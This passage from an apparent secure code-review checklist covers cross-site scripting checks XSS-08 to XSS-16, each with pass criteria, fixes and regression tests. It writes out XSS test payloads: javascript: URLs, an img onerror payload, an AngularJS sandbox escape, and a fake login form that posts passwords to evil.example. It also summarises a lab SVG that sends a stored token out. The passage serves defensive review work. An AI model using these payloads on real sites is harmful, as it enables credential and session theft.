  - Thymeleaf `th:href="${url}"`, Jinja2 `href="{{ url }}"`, Razor `href="@url"`, ERB `link_to name, url`: escaped but scheme not validated.
  - Java: OWASP Encoder `forUriComponent` covers components only.
- **Pass criteria:** User-supplied URLs are parsed with a real URL parser and their scheme is allowlisted (`https`, `http`, optionally `mailto`) before they are rendered or navigated to. Alternatively, the framework's URL sanitization is active and not bypassed.
- **Verify before reporting:**
  - URLs built from a constant base plus an encoded path or query component (`/users/${encodeURIComponent(id)}`) are fine.
  - Framework URL sanitization (Angular, Go `html/template`, React ≥19) means pass.
  - Redirect-target validation (open redirect) belongs to WEB-09. Report here only script execution through the scheme.
- **Secure pattern:** `const u = new URL(input, location.origin); if (!['https:','http:'].includes(u.protocol)) reject;` on the server and/or client, then render the normalized `u.href`. For links, add `rel="noopener noreferrer"` on `target=_blank` (WEB-17).
- **Insufficient fixes / anti-patterns:**
  - Denylisting the string `javascript:`.
  - `startsWith("http")` on the raw string without parsing.
  - HTML-escaping the URL.
- **Rating hints:**
  - Stored link clicked by other users: likelihood Medium (needs a click), impact High → High/Medium.
  - Automatic navigation sinks (`location = param`): likelihood High.
- **Fix constraints (for remediation tasks):**
  - Existing data may contain scheme-less URLs (`example.com`). Normalize by prefixing `https://` instead of rejecting them.
  - Regression test: `javascript:alert(1)`, `JaVaScRiPt:alert(1)`, ` javascript:alert(1)`, `data:text/html,<script>alert(1)</script>` are rejected or neutralized, and `https://example.com/x?y=1` still works.

### XSS-09 — Denylist filters, homemade escaping or input validation as the only XSS defense

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-184, CWE-180, CWE-116 · OWASP A05:2025 Injection (A03:2021) · typically a *flaw* (wrong defense chosen)
- **Tier:** P2 — judging homemade defenses needs tracing
- **Course:**
  - L08 v02: "You can use input validation if you want to, but independent of this you must ALWAYS perform data sanitation". The two reasons: critical content is sometimes legitimate, and validation rules change later.
  - L04 P2 s35: filter evasion (OWASP XSS Filter Evasion Cheat Sheet).
  - Lab 4.7: `<script>` was filtered, but `<img src='x' onerror=…>` executed. Denylisting is the challenge's central lesson.
  - L04 App s33: filtering only script tags leaves HTML injection.
  - L08 v06 encoding attack: the allowlist permitted `%` and digits, the JPA `URLConverter` decoded after validation, and `th:utext` rendered the result → stored XSS. Best practices: don't decode; if you must, "decode first, validate afterwards"; use sink defenses that "work even if input validation is done incorrectly".
  - Exam Q4g: the allowlist `^[.,% a-zA-Z0-9]{50,500}$` blocks `<>"'`, but `%` plus downstream decoding is the caveat.
  - Lab 8 Ch1: escaping only `"` is insufficient.
- **Applies when:** The code contains any XSS-oriented filter, custom escape routine or validation intended to stop markup.
- **Look for:**
  - Removal or rejection by pattern: `replace("<script>", "")`, `replaceAll("(?i)<script.*?>", "")`, `str_replace(['<script>','</script>'], '', $x)`, `contains("<script")`, regexes for `javascript:` or `on\w+=`.
  - Copy-pasted servlet "XSS filters" or request wrappers that rewrite parameters (`XSSRequestWrapper`, `stripXSS`).
  - Middleware such as `xss-clean` (deprecated) and `lusca.xssProtection`.
  - `strip_tags($x, '<b><a>')`: allowed tags keep their attributes, so `<b onmouseover=…>` survives.
  - Custom `escapeHtml()` functions that skip `'`, `&` or `/` contexts.
  - "Encode on input" (escaping before storage), followed by raw output or by decoding later.
  - A decode step after validation: `URLDecoder.decode`, `decodeURIComponent`, `html_entity_decode`, `StringEscapeUtils.unescapeHtml4`, Base64, or a JPA `AttributeConverter` / ORM hook that decodes.
  - Allowlist regexes that permit `<`, `>`, `"` or `'`, or encoding metacharacters (`%`, `&`, `#`, `\`) when a raw sink follows.
- **Language hints:**
  - Java: `@Pattern` with `%` + `@Convert(converter=…Decoder)` + `th:utext`.
  - PHP: `strip_tags`, `filter_var(FILTER_SANITIZE_STRING)` (deprecated).
  - Python: `bleach.clean(strip=True)` misused as an escaper, or `re.sub(r'<script.*?>', '', x)`.
  - JS: `str.replace(/<script>/gi, '')`, `xss-clean`.
  - .NET: `RequestValidation` relied upon.
- **Pass criteria:** The XSS defense is output encoding or sanitization at the sink. Any filters or validation are extra layers. No decode or transform step sits between validation and a raw sink.
- **Verify before reporting:**
  - If a filter exists **and** the sink escapes correctly, the filter is redundant. Report at most an info/hardening note, for example when it corrupts legitimate data.
  - It fails only when the filter is the only thing between the source and a raw sink.
  - Check every write path into the field (API, admin, import), not just the one with the filter.
- **Secure pattern:** Use escaping output constructs (XSS-01) or an allowlist sanitizer for HTML (XSS-10). Use allowlist input validation (whitelisting: characters + length) as a second layer only (L08 v05). Decode once at the boundary, then validate, or do not decode at all.
- **Insufficient fixes / anti-patterns:** Extending the denylist (`onerror`, `onload`, …), which never ends. Adding a WAF rule as "the fix" (virtual patch only, L04 App s20).
- **Rating hints:** Rate by the underlying sink (XSS-01/05). A bypassable filter does not lower likelihood: evasion payloads are public, so likelihood stays High.
- **Fix constraints (for remediation tasks):**
  - Removing a mangling filter changes how new data is stored. Decide how to handle legacy data that was stored already escaped (one-time migration, or render as is). Never decode legacy data into a raw sink.
  - Keep business-required validation (allowlist) and add output encoding.
  - Regression test with Lab 4.7's payload `<img src='x' onerror='alert(1)'>` and the v06 payload `%3Cscript%3Ealert%281%29%3C%2Fscript%3E`.

### XSS-10 — Rich text, Markdown or user HTML without a vetted allowlist sanitizer

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-116 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P1 — rich text without sanitizer; 1.3.1 L1
- **Course:**
  - L08 v02: raw output only "if you really want to deactivate data sanitation and know what you are doing".
  - L04 P2 s35: validation is not always possible ("forum about JavaScript").
  - Allowlist sanitizers and Markdown pipelines are `[added]`.
- **Applies when:** Users or admins can submit content that is meant to be rendered as HTML. Examples: WYSIWYG editors (TinyMCE, CKEditor, Quill, Trix), comments with formatting, CMS pages, bios, e-mail templates, Markdown.
- **Look for:**
  - The rendering path of rich-text fields (usually a raw construct, XSS-01/04) and whether a sanitizer runs before it.
  - Sanitizer misconfiguration:
    - DOMPurify `ADD_TAGS`/`ADD_ATTR` adding `script`/`iframe`/`on*`, `ALLOW_UNKNOWN_PROTOCOLS: true`, or sanitizing and then modifying or concatenating the result (mutation XSS);
    - sanitize-html `allowedTags: false` or `allowedAttributes: false` (allow all), `allowVulnerableTags: true`, `allowedSchemes` including `javascript`;
    - OWASP Java HTML Sanitizer `allowElements("script"|"iframe")`, `allowUrlProtocols("javascript")`, `allowAttributes("on…")`;
    - jsoup custom `Safelist` adding event attributes;
    - HTML Purifier `HTML.Trusted`;
    - Ganss.Xss `AllowedTags.Add("script")`.
  - Markdown with raw HTML enabled `[added]`:
    - marked (does not sanitize);
    - markdown-it `{ html: true }`, showdown, Python-Markdown (raw HTML passes);
    - remark-rehype `allowDangerousHtml` + `rehype-raw` without `rehype-sanitize`, react-markdown + `rehype-raw`;
    - goldmark `html.WithUnsafe()`, CommonMarker `UNSAFE`.
  - Sanitizing only client-side before upload, while other clients or the API store raw HTML.
  - Sanitize-then-transform (mutation XSS) [added]: the sanitizer is not the last step. Its output is re-parsed or re-serialized (`innerHTML` round trips, jQuery `.html()` of a sanitized node, server-side DOM re-serialization), decoded, truncated, has Markdown or emoji/link transforms applied, or is inserted into a different parent context (SVG/MathML namespace confusion, `<noscript>`, `<template>`, `<style>`).
  - Allowlists that keep `id` and `name` attributes (DOM clobbering, XSS-13) [added].
  - Outdated sanitizer versions with known bypasses. Note them for dependency review.
- **Language hints:**
  - JS: `DOMPurify.sanitize(x)`, `sanitize-html(x, opts)`, `xss` (js-xss).
  - Java: `new HtmlPolicyBuilder()...toFactory().sanitize(x)`, `Sanitizers.FORMATTING.and(Sanitizers.LINKS)`, jsoup `Jsoup.clean(x, Safelist.basic())`.
  - Python: `nh3.clean(x)` (bleach is deprecated).
  - Ruby: `sanitize(x)` / `Rails::Html::SafeListSanitizer`.
  - PHP: HTML Purifier.
  - .NET: `Ganss.Xss.HtmlSanitizer`.
  - Go: `bluemonday.UGCPolicy()`.
- **Pass criteria:** Every rich-content path runs a maintained allowlist sanitizer before rendering. The configuration excludes `script`, `style`, `iframe`, `object`, `embed`, `form`, `input`, `base`, `meta` and `on*` attributes, and allows URL schemes `http`/`https`/`mailto` only. The sanitizer is the last transformation before the sink: the sanitized string is not modified, decoded or re-parsed into another context afterwards `[added]`. `id`/`name` are not allowed, or are prefixed (DOMPurify `SANITIZE_NAMED_PROPS`) `[added]`.
- **Verify before reporting:**
  - Content only ever shown to its author (preview) is self-XSS → low.
  - Content authored only in the repository (docs built at build time) → pass.
  - Sanitization may happen on write in the backend. Confirm that every write path (API, import, admin) uses it.
- **Secure pattern:** Sanitize on output, close to the sink, or on write plus on output for defense in depth. Use a strict, explicit allowlist derived from the editor's features. For Markdown, disable raw HTML or pipe through `rehype-sanitize` / DOMPurify.
- **Insufficient fixes / anti-patterns:**
  - Regex "sanitizers".
  - `strip_tags` with an allowed-tag list.
  - Escaping only `<script>`.
  - Trusting the editor's client-side filtering.
- **Rating hints:** Rich content is usually shown to other users (comments, CMS), so likelihood High and impact High → High/Critical when unsanitized. A sanitizer with a single dangerous option counts as a fail with the same rating, because public bypasses exist.
- **Fix constraints (for remediation tasks):**
  - Preserve the supported formatting (bold, lists, links, images, tables): build the allowlist from the editor toolbar.
  - Check that existing stored content still renders, by running a sample of production-like data through the sanitizer.
  - Regression test with samples from the OWASP XSS Filter Evasion Cheat Sheet plus legitimate formatted content.

### XSS-11 — Wrong or missing Content-Type on responses carrying user data

- **Classification:** Kingdom K1 Input Validation and Representation (Representation) · STRIDE S, T, I · CWE-79, CWE-116, CWE-430 · OWASP A05:2025 Injection (A03:2021), A02:2025 Security Misconfiguration (A05:2021) · typically a *bug*
- **Tier:** P2 — response-type analysis per endpoint
- **Course:**
  - Lab 8 Ch1 (GlockenEmil 2.0): `GET /api/product/<id>` returned JSON with `Content-Type: text/html`. A posted question containing `<script>` executed when the API URL was opened directly, and it stole the token from localStorage. "Sounds like stored XSS but the main problem is the wrong content type." JSON-escaped `"` forced single-quote-only JS.
  - L09 s13-16: `produces = MediaType.APPLICATION_JSON_VALUE` / `consumes` restrict media types.
- **Applies when:** The project returns data (JSON, text, XML, files, JSONP) that can contain user-controlled content and that a browser can request directly (GET by URL).
- **Look for:**
  - API handlers that emit `text/html` explicitly or by framework default:
    - Flask view returning `str` (`text/html`);
    - Express `res.send(string)` (`text/html`);
    - Django `HttpResponse(json.dumps(x))` (default `text/html`) instead of `JsonResponse`;
    - PHP `echo json_encode($x)` without `header('Content-Type: application/json')` (PHP default `text/html`).
  - No Content-Type at all, which makes the browser sniff:
    - Servlet `getWriter().write(json)` without `setContentType`;
    - Go `w.Write` before setting the header (Go then sniffs with `http.DetectContentType`);
    - Node `res.end(x)`.
  - Spring `@ResponseBody String` / `ResponseEntity<String>` without `produces`. It can be served as `text/html` when the browser's `Accept` prefers it.
  - JSONP endpoints that reflect a `callback` parameter without `^[A-Za-z_$][\w$.]*$` validation.
  - Error handlers that answer API routes with HTML pages echoing input.
  - File and download endpoints that take the Content-Type from the upload metadata (`MultipartFile.getContentType()`, `$_FILES['x']['type']`, `req.file.mimetype`) or from the user-supplied extension.
  - Missing `X-Content-Type-Options: nosniff`. The header itself is checked in WEB-14.
  - Text responses (`text/html`, `text/plain`, `text/css`, `text/javascript`, `application/json` where relevant) without a `charset` parameter and without a `<meta charset>` in HTML (ASVS 5.0 4.1.1, L1) `[added]`. Browsers then guess the encoding: UTF-7 or ISO-2022-JP payloads bypass the HTML encoder (encoding-differential XSS).
  - JSONP support at all (ASVS 5.0 3.5.6): `callback`/`jsonp` parameters, Express `res.jsonp`, Spring `AbstractJsonpResponseBodyAdvice` (old versions), jQuery `dataType: 'jsonp'` on the client `[added]`.
- **Language hints:**
  - Spring: `@GetMapping(value=…, produces = MediaType.APPLICATION_JSON_VALUE)`.
  - Express: `res.json()`.
  - Flask: `jsonify()` / returning a dict.
  - Django: `JsonResponse`.
  - PHP: `header('Content-Type: application/json; charset=utf-8')`.
  - Go: `w.Header().Set("Content-Type", "application/json")` before `WriteHeader`/`Write`.
  - ASP.NET: `Ok(obj)` / `Json()`; avoid `Content(x, "text/html")`.
  - Rails: `render json:`.
- **Pass criteria:**
  - Every response carrying user-controlled data declares the correct type: `application/json` for JSON, `text/plain; charset=utf-8` for text.
  - HTML is produced only by escaping templates.
  - JSONP is absent (preferred, ASVS 5.0 3.5.6 `[added]`) or the callback is strictly validated.
  - Every text response declares `charset=utf-8` (or HTML declares it with `<meta charset>` in the first bytes) `[added]`.
  - `nosniff` is set (WEB-14).
- **Verify before reporting:**
  - Correct `application/json` plus `nosniff`: browsers will not render it as HTML even if it contains `<script>` → pass.
  - Endpoints that browsers cannot navigate to: POST-only with a JSON body, or internal service-to-service APIs not exposed to browsers → lower or na.
  - Data that is fully server-generated → not exploitable.
- **Secure pattern:** Set the content type explicitly per endpoint (`produces`, `res.json`, `JsonResponse`), plus global `nosniff`. Downloads use `Content-Disposition: attachment` with a server-determined type (XSS-12).
- **Insufficient fixes / anti-patterns:** Escaping only `"` in the JSON (the attacker uses `'`, Lab 8 Ch1). Client-side sanitization of the API data. Leaving `nosniff` off.
- **Rating hints:**
  - GET API reachable by a link, with stored user content and tokens in JS-readable storage: likelihood Medium-High, impact High → High (Lab 8 Ch1).
  - Otherwise Medium.
- **Fix constraints (for remediation tasks):**
  - Clients normally parse JSON regardless of the header (`fetch().json()` works the same), but check clients that branch on Content-Type. Migrate JSONP consumers to CORS before removing JSONP.
  - Regression integration test: for each API route, assert `Content-Type: application/json` and `nosniff`, including when the request is sent with `Accept: text/html`.

### XSS-12 — User-uploaded active content (SVG/HTML/XML) served inline from the app origin

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-434 · OWASP A05:2025 Injection (A03:2021) · typically a *flaw*
- **Tier:** P2 — upload serving context; ASVS 1.3.4 L2
- **Course:** Lab 4.6 (GlockenEmil 2.0 SVG): users post SVG images. "SVG is XML and may contain `<script>`/event handlers that execute when the image is rendered". A `<script>fetch(…localStorage.getItem('token'))</script>` inserted before `</svg>` stole the token of every viewer. Fix: sanitize SVG (strip scripts and handlers), or serve user images from a sandboxed origin, as attachments or with a restrictive CSP.
- **Applies when:** Users (including admins) can upload files that are later served back over HTTP.
- **Look for:**
  - Upload allowlists that include `image/svg+xml`, `.svg`, `.html`, `.htm`, `.xhtml`, `.xml`, `.xsl`, or that accept any type.
  - Serving routes for uploads (static mappings `/uploads/**`, `ResourceHandlerRegistry`, `express.static(uploadDir)`, `send_from_directory`, `FileResponse`, `readfile`) on the **same origin** as the app.
  - Responses that lack `Content-Disposition: attachment`, take their Content-Type from client metadata or the extension, or lack `nosniff` or `Content-Security-Policy: sandbox`.
  - SVG embedded through `<object>`, `<embed>`, `<iframe>` or `innerHTML` (scripts execute). With `<img>` scripts do not run, but opening the file URL directly does.
  - User avatars and attachments in rich-text editors.
  - HTML-to-PDF renderers fed with uploads. Those belong to INJ/FILE.
- **Language hints:**
  - Spring: `ResponseEntity.ok().header(CONTENT_DISPOSITION, "attachment").contentType(…)`.
  - Express: `res.attachment()`, `res.set('Content-Security-Policy',"sandbox; default-src 'none'")`.
  - Django: `FileResponse(f, as_attachment=True)`. Flask: `send_file(…, as_attachment=True, mimetype=…)`.
  - ASP.NET: `File(stream, type, fileDownloadName)`.
  - SVG sanitizers: DOMPurify (`USE_PROFILES: {svg: true}`), `svg-sanitizer` (PHP), or rasterize.
- **Pass criteria:** Active formats are rejected, sanitized or rasterized. Otherwise user files are served from a separate, cookieless sandbox origin, or with `Content-Disposition: attachment`, a server-determined Content-Type, `nosniff` and `CSP: sandbox`.
- **Verify before reporting:**
  - Files served from a different registrable domain (for example a `usercontent` CDN domain without app cookies or tokens) → pass.
  - Uploads restricted to admins are still stored XSS against other admins (do not trust internal users, L08 v02).
  - If a same-origin URL to the raw file exists, rendering only via `<img>` does not save it.
- **Secure pattern:** Separate the user-content origin, or serve with `attachment` + `nosniff` + `CSP: sandbox`. Allowlist raster image types and verify them by content. Sanitize SVG on upload.
- **Insufficient fixes / anti-patterns:**
  - Checking only the file extension.
  - Trusting the client's MIME type.
  - Regex-stripping `<script>` from SVG (event handlers and `foreignObject` remain).
- **Rating hints:** Shared content (community posts, avatars) viewed by authenticated users: likelihood High, impact High → High.
- **Fix constraints (for remediation tasks):**
  - `Content-Disposition: attachment` and CSP sandbox do not affect display through `<img src>`, so thumbnails and avatars keep working.
  - Keep download file names, applying RFC 6266 encoding.
  - Regression test: upload an SVG containing `<script>` and assert the response headers (attachment / sandbox / nosniff), or assert that the stored file contains no script.

### XSS-13 — HTML injection (markup without script)

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T · CWE-80 · OWASP A05:2025 Injection (A03:2021) · typically a *bug*
- **Tier:** P3 — scriptless injection, lower impact
- **Course:** L04 App s33-38:
  - HTML injection is "not as powerful as XSS" but applications are "more likely to be vulnerable … especially if they filter/sanitize only script-tags".
  - Exploit: close the existing form, then inject a fake login form that posts to `catcher.php`.
  - Browser reflected-XSS protection does not help. CSP "does not protect at all".
  - Fix: same as XSS (data sanitation, plus input validation where possible).
- **Applies when:** Any HTML output contains user data. This check is most relevant where script execution is already blocked (sanitizer, Angular `[innerHTML]`, CSP), because markup can still get through.
- **Look for:**
  - Sanitizer allowlists that keep `form`, `input`, `button`, `textarea`, `meta` (refresh redirect), `base` (hijacks relative URLs), `style`/`link` (CSS overlay, UI redress), `iframe`, or `img`/`a` with arbitrary URLs.
  - Dangling-markup exfiltration through an unclosed `<img src='//evil/?` `[added]`.
  - Filters that remove only `<script>` (Lab 4.7).
  - HTML e-mails built with user data (names, invitation texts, comments) without escaping. This enables phishing from a trusted sender `[added]`.
  - DOM clobbering (ASVS 5.0 3.2.3) `[added]`: scripts that read globals or document properties with fallbacks (`window.cfg || {}`, `window.config.url`, `document.x`, `document.getElementById(x)` results used as config, `form.action` read from named inputs) on pages that render sanitized user HTML keeping `id` or `name`. Injected `<a id=cfg href=…>` or `<form name=x>` overrides them and can lead to script URLs or XSS.
- **Language hints:**
  - The same constructs as XSS-01/04/10.
  - E-mail templates: Thymeleaf `TemplateEngine` with HTML mode, Jinja2 mail templates (check `autoescape`), ActionMailer views, Laravel Mailables (Blade `{{ }}` is safe), MJML/Handlebars mail templates (`{{{ }}}`).
- **Pass criteria:** User data in HTML (pages and e-mails) is escaped. Sanitizer allowlists exclude form, input, meta, base, style, link and iframe, and drop or namespace `id`/`name` where scripts look up globals `[added]`. Scripts use explicitly declared variables (`const cfg = …`, module scope) instead of implicit globals or `document.<name>` lookups `[added]`.
- **Verify before reporting:**
  - Angular's default sanitizer and DOMPurify's defaults drop `form` and `meta`. What remains, links and images, gives Low impact.
  - Plain-text e-mails → na.
- **Secure pattern:** Use escaping output, or tighten the sanitizer allowlist (XSS-10). E-mail template engines must have auto-escaping on.
- **Insufficient fixes / anti-patterns:** Relying on CSP (does not apply). Filtering only `<script>`.
- **Rating hints:** Fake login form on a trusted origin: likelihood Medium, impact Medium (credential phishing) → Medium. Limited to formatting or links: Low.
- **Fix constraints (for remediation tasks):** Keep the intended formatting tags. Regression test with the course's fake-form payload `</form><form action="https://evil.example/c"><input name="pass" type="password"></form>`; it must render inert.

### XSS-14 — Session cookies and auth tokens readable by injected JavaScript (damage limitation)

- **Classification:** Kingdom K3 Security Features · STRIDE I, S · CWE-1004, CWE-922 · OWASP A02:2025 Security Misconfiguration (A05:2021), A07:2025 Authentication Failures (A07:2021) · typically a *flaw* (design/config)
- **Tier:** P2 — damage limitation; ASVS 3.3.4 L2
- **Course:**
  - L04 P2 s25 notes: missing HttpOnly lets `document.cookie` be stolen. Even with HttpOnly, injected JS can still send authenticated requests (s35 notes).
  - L08 v05 demo: `server.servlet.session.cookie.http-only=false` lets `<script>alert(document.cookie)</script>` reveal JSESSIONID. "Don't disable it, there's no point in doing so."
  - L09 s56-59, s64 notes: use **session storage** "for security reasons". Local storage persists and is shared across tabs. A link-triggered XSS opens a new tab with empty session storage. In-memory storage is "not better". An HttpOnly cookie re-introduces CSRF, and "XSS attacks would still be devastating". Conclusion 2: "With SPAs, make sure that XSS is prevented!"
  - Labs 4.3, 4.5, 4.6 and Lab 8 Ch1: the `token` in localStorage was exfiltrated.
- **Applies when:** The application uses cookie sessions, or bearer tokens held by browser JS.
- **Look for:**
  - HttpOnly disabled or missing on session/auth cookies:
    - `server.servlet.session.cookie.http-only=false`, `cookie.setHttpOnly(false)`;
    - Express `res.cookie('jwt', t)` (HttpOnly is off by default);
    - `SESSION_COOKIE_HTTPONLY = False`;
    - PHP `session.cookie_httponly` unset (off by default);
    - ASP.NET `CookieOptions { HttpOnly = false }`;
    - hand-built `Set-Cookie` strings.
  - JS reading auth cookies through `document.cookie`.
  - Bearer or refresh tokens in `localStorage` (`localStorage.setItem('token'|'jwt'|'access_token'|'refresh_token', …)`).
  - Auth SDKs configured for localStorage `[added]`: auth0-spa-js `cacheLocation: 'localstorage'`, MSAL `cacheLocation: "localStorage"`, oidc-client-ts `userStore: new WebStorageStateStore({ store: localStorage })`.
  - Tokens rendered into page globals (`window.__TOKEN__`), `<meta>` or `data-*`. CSRF tokens are exempt.
  - Long-lived tokens in JS-readable storage.
  - Logout that does not remove the stored token.
- **Language hints:**
  - Spring Boot: `server.servlet.session.cookie.http-only` (default true).
  - Django: `SESSION_COOKIE_HTTPONLY` (default True).
  - Flask: `SESSION_COOKIE_HTTPONLY` (default True).
  - express-session: `cookie.httpOnly` (default true); `res.cookie` (default false).
  - PHP: `session.cookie_httponly=1`.
  - ASP.NET Core: auth cookie `HttpOnly` (default true).
  - Rails: session cookie HttpOnly by default.
  - Laravel: `config/session.php` `'http_only' => true`.
  - Angular, React and Vue SPAs: grep `localStorage.setItem` / `sessionStorage.setItem`.
- **Pass criteria:**
  - Session cookies are HttpOnly.
  - SPA bearer tokens are kept in sessionStorage (the course's choice) or in memory, are short-lived, and are removed on logout.
  - No long-lived refresh token sits in localStorage.
  - Nothing authentication-related is exposed in page globals.
- **Verify before reporting:**
  - CSRF-token cookies that JS must read (`XSRF-TOKEN`, Spring `CookieCsrfTokenRepository.withHttpOnlyFalse()`) are by design → not a finding. Preference cookies are irrelevant.
  - Native or mobile clients belong to MOB.
  - If SESS already reports the missing HttpOnly flag, reference that finding instead of duplicating it. Report the web-storage token exposure here.
- **Secure pattern:** Keep the HttpOnly default for session cookies. In SPAs use `sessionStorage.setItem('accesstoken', …)` and `removeItem` on logout (L09 s58). Use short token lifetimes. Above all, prevent XSS (XSS-01 to XSS-13).
- **Insufficient fixes / anti-patterns:**
  - Believing that HttpOnly or in-memory tokens "solve XSS". Injected JS still acts as the user.
  - Moving API tokens into cookies without CSRF protection. This trades XSS token theft for CSRF (WEB-01, L09 s55).
- **Rating hints:**
  - On its own this is a hardening issue: Low/Medium (localStorage plus long-lived tokens → Medium).
  - When combined with a confirmed XSS in the same origin, raise that XSS finding's impact. Token theft gives persistent account takeover beyond the session.
- **Fix constraints (for remediation tasks):**
  - Moving from localStorage to sessionStorage changes the UX (no persistence across tabs or restarts). Flag this as a product decision.
  - Switching to HttpOnly cookies requires CSRF protection and a CORS review (WEB-01/02/07).
  - Regression tests: `Set-Cookie` contains `HttpOnly`; an e2e test checks that `localStorage` holds no token after login and that storage is cleared after logout.

### XSS-15 — Content Security Policy as defense in depth against script injection

- **Classification:** Kingdom K* Environment (browser-enforced control) · STRIDE T, I · CWE-693, CWE-79 · OWASP A02:2025 Security Misconfiguration (A05:2021) · typically a *flaw* (missing hardening)
- **Tier:** P3 — CSP quality is defense in depth
- **Course:**
  - L04 P2 s37-38: CSP is mainly against XSS. "Whenever this header is used, all content – including JavaScripts – must be loaded from separate files. JavaScript code embedded in the web page is no longer executed". Examples: `default-src 'self'`; `default-src 'self'; img-src *; media-src media1.com media2.com; script-src scripts.supersecure.com`.
  - L04 P2 s44 notes: CSP does not help against DOM XSS run by a trusted script.
  - L04 App s33 notes: it does not help against HTML injection.
  - L04 P2 s36: browser reflected-XSS protection (`X-XSS-Protection`) is a second line only.
  - L04 P2 s36 notes: these are "second line of defense … no excuse to not implement an application in a secure way".
  - Lab 4.3 fix lists CSP.
- **Applies when:** The project serves HTML pages (SSR or SPA shell).
- **Look for:**
  - CSP definitions: response headers in code or middleware, framework config, `<meta http-equiv>`, reverse proxy, CDN and hosting configs. The header's presence and coverage are checked in WEB-13.
  - Weak `script-src` / `default-src`:
    - `'unsafe-inline'` without a nonce or hash (inline injection runs);
    - `'unsafe-eval'`;
    - `*`, `https:`, `http:`, `data:` or `blob:` in script sources;
    - broad CDN hosts that serve arbitrary packages, JSONP or AngularJS (cdnjs, jsdelivr, unpkg, ajax.googleapis.com) `[added]`.
  - Missing `object-src 'none'` and `base-uri`.
  - Static or reused nonces (cached HTML with a baked-in nonce, nonce generated once at startup), and nonces taken from the request `[added]`. Per-response nonces are ASVS 5.0 3.4.3 L3.
  - Policy only in `Report-Only`.
  - Inline event handlers (`onclick=`) or `javascript:` links in templates that block adopting a strict CSP.
  - Relying on `X-XSS-Protection: 1; mode=block` `[added]`. The auditor was removed from browsers; the current recommendation is `0` or omitting the header.
  - Trusted Types `[added]`: `require-trusted-types-for 'script'` declared but weakened by a permissive `default` policy (`trustedTypes.createPolicy('default', { createHTML: s => s })`), policies that pass strings through without DOMPurify, or `trusted-types` allowing `'allow-duplicates'` / `*`.
- **Language hints:**
  - Spring Security: `headers(h -> h.contentSecurityPolicy(c -> c.policyDirectives("script-src 'self'; object-src 'none'; base-uri 'none'")))`.
  - helmet: `contentSecurityPolicy({ directives: { scriptSrc: ["'self'", (req, res) => "'nonce-" + res.locals.nonce + "'"] } })`.
  - Django: `django-csp` / `SECURE_CSP` (Django ≥6.0).
  - Rails: `content_security_policy` initializer + `content_security_policy_nonce_generator`.
  - ASP.NET: header middleware / NWebsec. Laravel: `spatie/laravel-csp`. Next.js: middleware nonce.
  - nginx: `add_header Content-Security-Policy "…" always`.
- **Pass criteria:**
  - Either an enforced CSP with a nonce/hash-based `script-src` (optionally `'strict-dynamic'`) or a tight own-origin allowlist, with no `'unsafe-inline'`/`'unsafe-eval'` for scripts, `object-src 'none'` and `base-uri 'none'|'self'`;
  - or a documented reason why there is no CSP (non-HTML API).
  - In both cases the application does not rely on CSP as its primary XSS defense.
- **Verify before reporting:**
  - The CSP may be set outside the repository (ingress, CDN, hosting). Search deployment files. If they are absent, use not_verified, not fail.
  - Frameworks that need `'unsafe-eval'` (AngularJS, Vue runtime compiler) are a known limitation. Note it.
  - A missing or weak CSP is not itself XSS. Classify it as hardening.
- **Secure pattern:** Move all JS into files (course). Use a per-response nonce generated by the framework. Policy: `script-src 'nonce-…' 'strict-dynamic'; object-src 'none'; base-uri 'none'`. Optionally add `require-trusted-types-for 'script'` `[added]`. Roll out in Report-Only first.
- **Insufficient fixes / anti-patterns:**
  - CSP with `'unsafe-inline'` "to make it work".
  - Treating a CSP as the fix for an XSS sink.
  - Relying on `X-XSS-Protection`.
- **Rating hints:**
  - Standalone: Low (defense in depth).
  - Medium if confirmed XSS findings exist that a correct CSP would have blocked.
  - Never downgrade a real XSS sink to pass because a CSP exists.
- **Fix constraints (for remediation tasks):**
  - A CSP can break inline scripts and styles, analytics, tag managers and third-party widgets. Inventory them, start with `Content-Security-Policy-Report-Only` plus a reporting endpoint, then enforce.
  - Regression tests: a header assertion per HTML route, and an e2e check that no CSP violations are logged on main pages.

### XSS-16 — Client-side template injection (server data compiled by client templates)

- **Classification:** Kingdom K1 Input Validation and Representation · STRIDE S, T, I, E · CWE-79, CWE-1336 · OWASP A05:2025 Injection (A03:2021) · typically a *bug* `[added]`
- **Tier:** P2 — framework-specific CSTI, conditional
- **Course:** `[added]` Not covered by the course. It follows from the course's "know your framework" lesson (L08, L09 s65): HTML escaping on the server does not neutralize client template syntax such as `{{ }}`.
- **Applies when:** Server-rendered pages contain regions compiled at runtime by a client-side template engine. Examples: AngularJS 1.x `ng-app`, Vue with in-DOM templates or the runtime compiler, Alpine.js, Knockout, browser-side Handlebars. Also applies when user strings are compiled as client templates.
- **Look for:**
  - User data, correctly HTML-escaped by Thymeleaf, Jinja, Razor or ERB, rendered inside an element managed by:
    - AngularJS (`ng-app`, `ng-controller`): `{{constructor.constructor('alert(1)')()}}`;
    - Vue mounted on server HTML (`createApp({}).mount('#app')` without `template`/SFC, the full build `vue.global.js` / `vue.esm-bundler.js`, Vue 2 `new Vue({ el: '#app' })`);
    - Alpine (`x-data` scope with `x-html` or expressions);
    - Knockout `data-bind`.
  - User input used as a template: `Vue.compile(str)`, `template: userString`, AngularJS `$compile(userHtml)(scope)`, `_.template(userString)`, `Handlebars.compile(userString)` in the browser.
  - Missing `ng-non-bindable` / `v-pre` around user-content containers.
- **Language hints:**
  - AngularJS: `ng-non-bindable`.
  - Vue: `v-pre`. Precompiled SFCs (`.vue` built by Vite/webpack) are not affected.
  - DOMPurify: `SAFE_FOR_TEMPLATES: true` strips `{{ }}`, `${ }` and `<% %>`.
  - Server-side: HTML-escape `{` as `&#123;` for these regions.
- **Pass criteria:** User data never appears inside client-compiled template regions without `ng-non-bindable`/`v-pre`. Client templates are precompiled or constant, never built from user strings.
- **Verify before reporting:**
  - Angular 2+ (AOT), React, Svelte and precompiled Vue SFCs do not compile runtime templates from the DOM → na.
  - Confirm that the client framework actually mounts over the region that contains the user data.
- **Secure pattern:** Keep server-rendered user content outside client template roots, or mark it non-bindable. Migrate away from AngularJS (end of life) `[added]`.
- **Insufficient fixes / anti-patterns:**
  - Relying on server-side HTML escaping.
  - Denylisting `constructor`. Sandbox escapes are public.
